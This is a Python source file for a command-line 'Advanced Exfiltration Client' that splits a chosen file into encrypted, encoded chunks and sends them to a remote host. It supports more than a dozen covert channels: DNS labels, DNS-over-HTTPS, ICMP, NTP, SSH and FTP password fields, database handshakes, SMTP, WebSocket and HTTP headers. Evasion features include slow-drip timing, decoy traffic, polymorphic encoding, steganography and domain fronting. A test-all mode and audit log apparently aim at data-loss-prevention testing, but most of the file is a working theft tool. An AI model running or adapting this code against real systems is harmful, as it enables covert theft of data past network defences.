import argparse
import base64
import json
import logging
import math
import os
import random
import socket
import struct
import time
import urllib.parse
import uuid
import zlib
import gzip
import hashlib
import requests
import ftplib
import smtplib
from io import BytesIO

try:
    import paramiko
except ImportError:
    paramiko = None

try:
    import websockets
    import asyncio
    HAS_WEBSOCKETS = True
except ImportError:
    HAS_WEBSOCKETS = False

try:
    from PIL import Image
    HAS_PIL = True
except ImportError:
    HAS_PIL = False

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')

def xor_crypt(data: bytes, key: str) -> bytes:
    key_bytes = key.encode()
    return bytes(a ^ key_bytes[i % len(key_bytes)] for i, a in enumerate(data))


# ==========================================
# Traffic Profiles
# ==========================================
PROFILES = {
    'bulk':     {'delay': 0,    'jitter': 0,    'desc': 'No delay, maximum speed'},
    'normal':   {'delay': 0.5,  'jitter': 0.2,  'desc': 'Standard pacing'},
    'human':    {'delay': 5.0,  'jitter': 3.0,  'desc': 'Mimics human browsing patterns'},
    'slow-drip':{'delay': 60.0, 'jitter': 30.0, 'desc': 'APT-style, very slow exfil'},
}


# ==========================================
# Steganography Module
# ==========================================
def stego_encode(payload_bytes: bytes) -> bytes:
    """Embed payload into a PNG image using LSB steganography."""
    if not HAS_PIL:
        logging.warning("PIL not installed, falling back to raw payload.")
        return payload_bytes
    
    size_bytes = struct.pack('>I', len(payload_bytes))
    data_to_embed = size_bytes + payload_bytes
    bits_needed = len(data_to_embed) * 8
    
    # Image size: ceil(sqrt(bits_needed/3)) + margin
    px = max(int(math.ceil(math.sqrt(bits_needed / 3))) + 10, 50)
    
    img = Image.new('RGB', (px, px))
    pixels = []
    for _ in range(px * px):
        pixels.append((random.randint(0, 255), random.randint(0, 255), random.randint(0, 255)))
    img.putdata(pixels)
    
    pixels = list(img.getdata())
    bit_index = 0
    for i, (r, g, b) in enumerate(pixels):
        new_rgb = []
        for channel in (r, g, b):
            if bit_index < bits_needed:
                byte_idx = bit_index // 8
                bit_pos = 7 - (bit_index % 8)
                bit = (data_to_embed[byte_idx] >> bit_pos) & 1
                new_rgb.append((channel & 0xFE) | bit)
                bit_index += 1
            else:
                new_rgb.append(channel)
        pixels[i] = tuple(new_rgb)
    
    img.putdata(pixels)
    buf = BytesIO()
    img.save(buf, format='PNG')
    return buf.getvalue()


# ==========================================
# Main Client Class
# ==========================================
class ExfiltrationClient:
    def __init__(self, target_url, protocol, file_path, key, max_chunk_size,
                 profile='normal', delay=0, jitter=0, domain=None, dns_type='A',
                 scope='default', compression='zlib', encoding='base64',
                 decoy=False, audit_log=None, port_overrides=None,
                 polymorphic=False, stego=False, front_domain=None,
                 retry_count=3, state_file=None):
        self.target_url = target_url.rstrip('/')
        self.protocol = protocol.lower()
        self.file_path = file_path
        self.key = key
        self.max_chunk_size = max_chunk_size
        self.profile = profile
        self.delay = delay
        self.jitter = jitter
        self.domain = domain
        self.dns_type = dns_type.upper()
        self.scope = scope
        self.compression = compression.lower()
        self.encoding = encoding.lower()
        self.decoy = decoy
        self.audit_log = audit_log
        self.port_overrides = port_overrides or {}
        self.polymorphic = polymorphic
        self.stego = stego
        self.front_domain = front_domain
        self.retry_count = retry_count
        self.state_file = state_file
        self.file_id = str(uuid.uuid4())
        self.filename = os.path.basename(file_path) if file_path else "probe"
        self.file_hash = None
        
        # Apply profile defaults if delay/jitter not explicitly set
        if profile in PROFILES and delay == 0 and jitter == 0:
            self.delay = PROFILES[profile]['delay']
            self.jitter = PROFILES[profile]['jitter']
        
        if self.audit_log:
            logging.info(f"Audit mode: JSON -> {self.audit_log}")
            with open(self.audit_log, 'w') as f:
                pass

    # ==========================================
    # Chunk Preparation
    # ==========================================
    def prepare_chunks(self) -> list:
        if not os.path.exists(self.file_path):
            logging.error(f"File not found: {self.file_path}")
            return []
        with open(self.file_path, 'rb') as f:
            file_data = f.read()
        
        # Compute file integrity hash
        self.file_hash = hashlib.sha256(file_data).hexdigest()
        
        # Protocol-aware chunk size capping
        # DNS labels max 63 chars each, 253 total. After encoding overhead, ~110 raw bytes is safe.
        effective_chunk_size = self.max_chunk_size
        if self.protocol in ('dns', 'doh'):
            effective_chunk_size = min(effective_chunk_size, 110)
        
        total_chunks = math.ceil(len(file_data) / effective_chunk_size)
        logging.info(f"File: {self.filename}, Size: {len(file_data)}B, Chunks: {total_chunks}, SHA256: {self.file_hash[:16]}...")
        
        chunks = []
        encodings_cycle = ['base64', 'hex']
        compressions_cycle = ['zlib', 'gzip', 'none']
        
        for i in range(total_chunks):
            start = i * effective_chunk_size
            chunk_data = file_data[start:start + effective_chunk_size]
            chunk_b64 = base64.b64encode(chunk_data).decode('utf-8')
            
            metadata = {
                "file_id": self.file_id,
                "filename": self.filename,
                "scope": self.scope,
                "seq": i,
                "total": total_chunks,
                "data": chunk_b64,
                "sha256": self.file_hash
            }
            json_meta = json.dumps(metadata).encode('utf-8')
            
            # Polymorphic: rotate encoding/compression per chunk
            if self.polymorphic:
                comp = compressions_cycle[i % len(compressions_cycle)]
                enc = encodings_cycle[i % len(encodings_cycle)]
            else:
                comp = self.compression
                enc = self.encoding
            
            if comp == 'zlib':
                processed_data = zlib.compress(json_meta)
            elif comp == 'gzip':
                processed_data = gzip.compress(json_meta)
            else:
                processed_data = json_meta
                
            encrypted = xor_crypt(processed_data, self.key)
            
            if enc == 'hex':
                chunk_str = encrypted.hex()
            else:
                chunk_str = base64.b64encode(encrypted).decode('utf-8')
            
            # Steganography: embed payload in image
            if self.stego and self.protocol.startswith('http'):
                stego_data = stego_encode(chunk_str.encode('utf-8'))
                chunk_str = base64.b64encode(stego_data).decode('utf-8')
                
            chunks.append((i, chunk_str))
        return chunks

    # ==========================================
    # Utility
    # ==========================================
    def _sleep_jitter(self):
        if self.delay > 0:
            j = random.uniform(-self.jitter, self.jitter)
            sleep_time = max(0.1, self.delay + j)
            time.sleep(sleep_time)

    def _send_decoy(self):
        destinations = ['google.com', 'cloudflare.com', 'amazon.com', 'microsoft.com', 'apple.com']
        target = random.choice(destinations)
        protos = ['http', 'dns', 'ntp']
        proto = random.choice(protos)
        try:
            if proto == 'http':
                requests.get(f"http://{target}", timeout=2)
            elif proto == 'dns':
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.settimeout(2)
                txid = struct.pack('>H', random.randint(0, 65535))
                name = b''
                for part in target.split('.'):
                    name += struct.pack('B', len(part)) + part.encode()
                name += b'\x00'
                s.sendto(txid + b'\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' + name + b'\x00\x01\x00\x01', ('8.8.8.8', 53))
                s.close()
            elif proto == 'ntp':
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.settimeout(2)
                s.sendto(b'\x1b' + 47 * b'\0', (target, 123))
                s.close()
            self._log_audit('DECOY', proto.upper(), target, 0, True)
        except Exception:
            pass

    def _log_audit(self, pkt_type, protocol, dest, size, success=None, details=None):
        if not self.audit_log:
            return
        entry = {
            "timestamp": time.strftime('%Y-%m-%dT%H:%M:%S'),
            "type": pkt_type,
            "protocol": protocol,
            "destination": dest,
            "size_bytes": size,
            "success": success,
            "metadata": {
                "compression": self.compression,
                "encoding": self.encoding,
                "scope": self.scope,
                "file_id": self.file_id,
                "polymorphic": self.polymorphic,
                "stego": self.stego
            }
        }
        if details:
            entry["network_details"] = details
        with open(self.audit_log, 'a') as f:
            f.write(json.dumps(entry) + "\n")

    def _get_host_port(self, default_port):
        url = self.target_url
        if '://' not in url:
            url = f"tcp://{url}"
        parsed = urllib.parse.urlparse(url)
        host = parsed.hostname
        port = parsed.port
        if not port:
            proto_key = self.protocol.split('-')[0]  # http-get -> http
            port = self.port_overrides.get(proto_key, default_port)
        return host, port

    def _send_with_retry(self, send_fn, seq, payload, proto_name):
        for attempt in range(self.retry_count):
            try:
                result = send_fn(seq, payload)
                self._log_audit('EXFIL', proto_name, self.target_url, len(payload), True,
                                {"attempt": attempt + 1, "seq": seq})
                return result
            except Exception as e:
                backoff = (2 ** attempt) + random.uniform(0, 1)
                logging.warning(f"[{proto_name}] Chunk {seq} attempt {attempt+1} failed: {e}. Retry in {backoff:.1f}s")
                if attempt < self.retry_count - 1:
                    time.sleep(backoff)
                else:
                    self._log_audit('EXFIL', proto_name, self.target_url, len(payload), False,
                                    {"error": str(e), "attempts": self.retry_count})
                    raise

    # ==========================================
    # State Management (Resume)
    # ==========================================
    def _load_state(self):
        if self.state_file and os.path.exists(self.state_file):
            with open(self.state_file, 'r') as f:
                return json.load(f)
        return {"completed_chunks": []}

    def _save_state(self, completed_chunks):
        if self.state_file:
            with open(self.state_file, 'w') as f:
                json.dump({"file_id": self.file_id, "completed_chunks": completed_chunks}, f)

    # ==========================================
    # HTTP Methods (GET / POST / Header)
    # ==========================================
    def send_chunk_http_get(self, seq, payload):
        url = self.target_url
        if '://' not in url:
            url = f"http://{url}"
        parsed = urllib.parse.urlparse(url)
        if not parsed.port:
            p = self.port_overrides.get('http', 8080)
            url = f"{url.rstrip('/')}:{p}"
        target_url = f"{url.rstrip('/')}/search?q={urllib.parse.quote(payload)}&seq={seq}"
        headers = {}
        if self.front_domain:
            headers['Host'] = self.front_domain
        resp = requests.get(target_url, headers=headers, timeout=10)
        return resp

    def send_chunk_http_post(self, seq, payload):
        url = self.target_url
        if '://' not in url:
            url = f"http://{url}"
        parsed = urllib.parse.urlparse(url)
        if not parsed.port:
            p = self.port_overrides.get('http', 8080)
            url = f"{url.rstrip('/')}:{p}"
        target_url = f"{url.rstrip('/')}/api/data"
        headers = {'Content-Type': 'application/octet-stream'}
        if self.front_domain:
            headers['Host'] = self.front_domain
        resp = requests.post(target_url, headers=headers, data=payload, timeout=10)
        return resp

    def send_chunk_http_header(self, seq, payload):
        url = self.target_url
        if '://' not in url:
            url = f"http://{url}"
        parsed = urllib.parse.urlparse(url)
        if not parsed.port:
            p = self.port_overrides.get('http', 8080)
            url = f"{url.rstrip('/')}:{p}"
        target_url = f"{url.rstrip('/')}/status"
        # Split across multiple headers for stealth
        headers = {
            'Cookie': f'session={payload}',
            'X-Request-ID': payload[:64] if len(payload) > 64 else payload,
            'Authorization': f'Bearer {payload}',
        }
        if self.front_domain:
            headers['Host'] = self.front_domain
        resp = requests.get(target_url, headers=headers, timeout=10)
        return resp

    # ==========================================
    # Legacy HTTP (backward compat)
    # ==========================================
    def send_chunk_http(self, seq, payload):
        return self.send_chunk_http_post(seq, payload)

    # ==========================================
    # FTP
    # ==========================================
    def send_chunk_ftp(self, seq, payload):
        host, port = self._get_host_port(2121)
        ftp = ftplib.FTP()
        ftp.connect(host, port, timeout=10)
        try:
            ftp.login("user", payload)
        except Exception:
            pass
        ftp.quit()

    # ==========================================
    # SSH
    # ==========================================
    def send_chunk_ssh(self, seq, payload):
        if not paramiko:
            raise RuntimeError("Paramiko missing")
        host, port = self._get_host_port(2222)
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(host, port=port, username="root", password=payload, timeout=10, allow_agent=False, look_for_keys=False)
        except Exception:
            pass  # Auth failure expected

    # ==========================================
    # MySQL
    # ==========================================
    def send_chunk_mysql(self, seq, payload):
        host, port = self._get_host_port(13306)
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((host, port))
        s.recv(1024)
        p = payload.encode('utf-8')
        pkt = b'\x85\xa6\x3f\x20\x00\x00\x00\x01\x21' + (b'\x00' * 23) + p + b'\x00'
        s.sendall(struct.pack('<I', len(pkt))[:3] + b'\x01' + pkt)
        s.close()

    # ==========================================
    # MongoDB
    # ==========================================
    def send_chunk_mongo(self, seq, payload):
        host, port = self._get_host_port(27017)
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((host, port))
        p = payload.encode('utf-8')
        msg = b'\x00\x00\x00\x00admin.$cmd\x00\x00\x00\x00\x00\xff\xff\xff\xff'
        msg += b'\x13\x00\x00\x00\x02isMaster\x00\x01\x00\x00\x00' + p + b'\x00'
        s.sendall(struct.pack('<iiii', len(msg)+16, 1, 0, 2004) + msg)
        s.recv(1024)
        s.close()

    # ==========================================
    # PostgreSQL
    # ==========================================
    def send_chunk_postgres(self, seq, payload):
        host, port = self._get_host_port(15432)
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((host, port))
        p = payload.encode('utf-8')
        msg = struct.pack('>i', 196608) + b'user\x00' + p + b'\x00\x00'
        s.sendall(struct.pack('>i', len(msg)+4) + msg)
        s.recv(1024)
        s.close()

    # ==========================================
    # DNS
    # ==========================================
    def send_chunk_dns(self, seq, payload):
        host, port = self._get_host_port(5454)
        
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(5)
        txid = struct.pack('>H', random.randint(0, 65535))
        
        name = b''
        # Labels: max 63 chars each
        for i in range(0, len(payload), 62):
            label = payload[i:i+62].replace('/', '-').replace('+', '_')
            name += struct.pack('B', len(label)) + label.encode('ascii')
        
        target = self.domain if self.domain else "exfil.test"
        for label in target.split('.'):
            if label:
                name += struct.pack('B', len(label)) + label.encode('ascii')
        name += b'\x00'
        
        qtypes = {'A': 1, 'TXT': 16, 'CNAME': 5, 'MX': 15}
        qtype = struct.pack('>H', qtypes.get(self.dns_type, 1))
        
        # Send the DNS query
        s.sendto(txid + b'\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' + name + qtype + b'\x00\x01', (host, port))
        s.close()

    # ==========================================
    # DNS-over-HTTPS (DoH)
    # ==========================================
    def send_chunk_doh(self, seq, payload):
        # Encode payload as DNS subdomain query via DoH (looks like normal HTTPS)
        target = self.domain if self.domain else "exfil.test"
        short_payload = payload[:60].replace('/', '-').replace('+', '_')
        query_name = f"{short_payload}.{target}"
        
        doh_endpoints = [
            'https://cloudflare-dns.com/dns-query',
            'https://dns.google/resolve',
        ]
        endpoint = random.choice(doh_endpoints)
        
        headers = {'Accept': 'application/dns-json'}
        if self.front_domain:
            headers['Host'] = self.front_domain
        
        resp = requests.get(f"{endpoint}?name={query_name}&type=A", headers=headers, timeout=10)
        return resp

    # ==========================================
    # ICMP
    # ==========================================
    def send_chunk_icmp(self, seq, payload):
        host, _ = self._get_host_port(0)
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        icmp_id = random.randint(0, 65535)
        header = struct.pack('bbHHh', 8, 0, 0, icmp_id, seq)
        data = payload.encode('ascii')
        
        def checksum(source):
            s = 0
            for i in range(0, len(source) - 1, 2):
                s += source[i+1] * 256 + source[i]
                s &= 0xffffffff
            if len(source) % 2:
                s += source[-1]
                s &= 0xffffffff
            s = (s >> 16) + (s & 0xffff)
            s += s >> 16
            return ~s & 0xffff

        cs = checksum(header + data)
        header = struct.pack('bbHHh', 8, 0, socket.htons(cs), icmp_id, seq)
        s.sendto(header + data, (host, 1))
        s.close()

    # ==========================================
    # NTP
    # ==========================================
    def send_chunk_ntp(self, seq, payload):
        host, port = self._get_host_port(12345)
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        ntp_header = b'\x23' + b'\x00' * 47
        s.sendto(ntp_header + payload.encode('ascii'), (host, port))
        s.close()

    # ==========================================
    # SMTP
    # ==========================================
    def send_chunk_smtp(self, seq, payload):
        host, port = self._get_host_port(2525)
        smtp = smtplib.SMTP(host, port, timeout=10)
        smtp.ehlo('client.local')
        msg = f"From: test@internal.local\r\nTo: exfil@target.local\r\nSubject: Report {seq}\r\n\r\n{payload}"
        smtp.sendmail("test@internal.local", "exfil@target.local", msg)
        smtp.quit()

    # ==========================================
    # WebSocket
    # ==========================================
    def send_chunk_websocket(self, seq, payload):
        if not HAS_WEBSOCKETS:
            raise RuntimeError("websockets library not installed")
        host, port = self._get_host_port(8765)
        
        async def _send():
            async with websockets.connect(f"ws://{host}:{port}") as ws:
                await ws.send(payload)
                await ws.recv()
        
        asyncio.get_event_loop().run_until_complete(_send())

    # ==========================================
    # Test-All Engine
    # ==========================================
    def run_test_all(self):
        logging.info("=== COMPREHENSIVE ENVIRONMENT TEST ===")
        logging.info("Report will be generated on the SERVER side.")
        protocols = ['http-get', 'http-post', 'http-header', 'dns', 'doh', 'ntp', 'icmp',
                     'ftp', 'ssh', 'mysql', 'mongo', 'postgres', 'smtp', 'websocket']
        encodings = ['base64', 'hex']
        compressions = ['zlib', 'gzip', 'none']
        sizes = [50, 500, 2000]

        test_file = "/tmp/dlp_test_probe.txt"
        with open(test_file, 'w') as f:
            f.write("PROBE_DATA_" + "A" * 100)

        total = len(protocols) * len(encodings) * len(compressions) * len(sizes)
        current = 0
        
        for proto in protocols:
            for enc in encodings:
                for comp in compressions:
                    for size in sizes:
                        current += 1
                        logging.info(f"[{current}/{total}] {proto} | {enc} | {comp} | {size}")
                        orig = (self.protocol, self.encoding, self.compression, self.max_chunk_size, self.file_path)
                        self.protocol = proto
                        self.encoding = enc
                        self.compression = comp
                        self.max_chunk_size = size
                        self.file_path = test_file

                        success = False
                        try:
                            chunks = self.prepare_chunks()
                            if chunks:
                                _, payload = chunks[0]
                                send_fn = self._get_send_fn(proto)
                                if send_fn:
                                    result = send_fn(0, payload)
                                    if hasattr(result, 'status_code'):
                                        success = result.status_code == 200
                                    else:
                                        success = True
                        except Exception as e:
                            logging.debug(f"Test failed: {proto}/{enc}/{comp}: {e}")
                        
                        self._log_audit('TEST', proto.upper(), self.target_url, 0, success,
                                        {"encoding": enc, "compression": comp, "chunk_size": size})
                        self.protocol, self.encoding, self.compression, self.max_chunk_size, self.file_path = orig

        logging.info("=== TEST COMPLETE. Check SERVER for bypass report. ===")

    def _get_send_fn(self, proto):
        mapping = {
            'http': self.send_chunk_http, 'http-get': self.send_chunk_http_get,
            'http-post': self.send_chunk_http_post, 'http-header': self.send_chunk_http_header,
            'ftp': self.send_chunk_ftp, 'ssh': self.send_chunk_ssh,
            'mysql': self.send_chunk_mysql, 'mongo': self.send_chunk_mongo,
            'postgres': self.send_chunk_postgres, 'dns': self.send_chunk_dns,
            'doh': self.send_chunk_doh, 'icmp': self.send_chunk_icmp,
            'ntp': self.send_chunk_ntp, 'smtp': self.send_chunk_smtp,
            'websocket': self.send_chunk_websocket,
        }
        return mapping.get(proto)

    # ==========================================
    # Main Exfiltration Loop
    # ==========================================
    def start(self):
        chunks = self.prepare_chunks()
        if not chunks:
            return
        
        # Resume support
        state = self._load_state()
        completed = set(state.get("completed_chunks", []))
        remaining = [(seq, p) for seq, p in chunks if seq not in completed]
        
        if len(remaining) < len(chunks):
            logging.info(f"Resuming: {len(chunks) - len(remaining)} chunks already sent.")
        
        txn_id = self.file_id[:8]
        logging.info(f"[TXN:{txn_id}] Exfiltrating {len(remaining)}/{len(chunks)} packets via {self.protocol.upper()}")
        send_fn = self._get_send_fn(self.protocol)
        if not send_fn:
            logging.error(f"Unknown protocol: {self.protocol}")
            return

        for seq, payload in remaining:
            if self.decoy:
                for _ in range(random.randint(1, 3)):
                    self._send_decoy()
                    self._sleep_jitter()
            
            self._sleep_jitter()
            pkt_num = seq + 1
            total = len(chunks)
            logging.info(f"[TXN:{txn_id}] PKT {pkt_num}/{total} | {self.protocol.upper()} | {len(payload)}B")
            try:
                self._send_with_retry(send_fn, seq, payload, self.protocol.upper())
                completed.add(seq)
                self._save_state(list(completed))
            except Exception as e:
                logging.error(f"[TXN:{txn_id}] PKT {pkt_num}/{total} FAILED: {e}")
                continue
            
        logging.info(f"[TXN:{txn_id}] Exfiltration complete. {len(completed)}/{len(chunks)} packets sent.")


# ==========================================
# CLI
# ==========================================
def main():
    parser = argparse.ArgumentParser(description="Advanced Exfiltration Client")
    parser.add_argument('-f', '--file', help='File to exfiltrate')
    parser.add_argument('-k', '--key', required=True)
    parser.add_argument('-u', '--url', default='127.0.0.1')
    parser.add_argument('-m', '--max-size', type=int, default=100)
    parser.add_argument('-p', '--profile', choices=list(PROFILES.keys()), default='normal')
    parser.add_argument('--protocol', choices=[
        'http', 'http-get', 'http-post', 'http-header',
        'ftp', 'ssh', 'mysql', 'mongo', 'postgres',
        'dns', 'doh', 'icmp', 'ntp', 'smtp', 'websocket'
    ], default='http')
    parser.add_argument('--delay', type=float, default=0)
    parser.add_argument('--jitter', type=float, default=0)
    parser.add_argument('--domain', type=str)
    parser.add_argument('--dns-type', default='A')
    parser.add_argument('--scope', default='default')
    parser.add_argument('--compression', choices=['zlib', 'gzip', 'none'], default='zlib')
    parser.add_argument('--encoding', choices=['base64', 'hex'], default='base64')
    parser.add_argument('--decoy', action='store_true', help='Enable decoy traffic')
    parser.add_argument('--audit', type=str, metavar='LOG', help='JSONL audit log')
    parser.add_argument('--test-all', action='store_true')
    
    # Stealth features
    parser.add_argument('--polymorphic', action='store_true', help='Rotate encoding/compression per chunk')
    parser.add_argument('--stego', action='store_true', help='Embed payloads in images (LSB)')
    parser.add_argument('--front-domain', type=str, help='Domain fronting Host header')
    
    # Reliability
    parser.add_argument('--retry', type=int, default=3, help='Retry count per chunk')
    parser.add_argument('--resume', type=str, metavar='STATE_FILE', help='State file for resume support')
    
    # Port overrides
    parser.add_argument('--http-port', type=int)
    parser.add_argument('--ftp-port', type=int)
    parser.add_argument('--ssh-port', type=int)
    parser.add_argument('--mysql-port', type=int)
    parser.add_argument('--mongo-port', type=int)
    parser.add_argument('--postgres-port', type=int)
    parser.add_argument('--dns-port', type=int)
    parser.add_argument('--ntp-port', type=int)
    parser.add_argument('--smtp-port', type=int)
    parser.add_argument('--ws-port', type=int)
    
    args = parser.parse_args()

    if not args.test_all and not args.file:
        parser.error("--file is required unless --test-all is used")

    overrides = {}
    for proto in ['http', 'ftp', 'ssh', 'mysql', 'mongo', 'postgres', 'dns', 'ntp', 'smtp', 'ws']:
        val = getattr(args, f'{proto}_port', None)
        if val:
            overrides[proto] = val

    client = ExfiltrationClient(
        args.url, args.protocol, args.file or "dummy.txt", args.key, args.max_size,
        args.profile, args.delay, args.jitter, args.domain, args.dns_type,
        args.scope, args.compression, args.encoding, args.decoy, args.audit,
        overrides, args.polymorphic, args.stego, args.front_domain,
        args.retry, args.resume
    )
    
    if args.test_all:
        client.run_test_all()
    else:
        client.start()

if __name__ == '__main__':
    main()
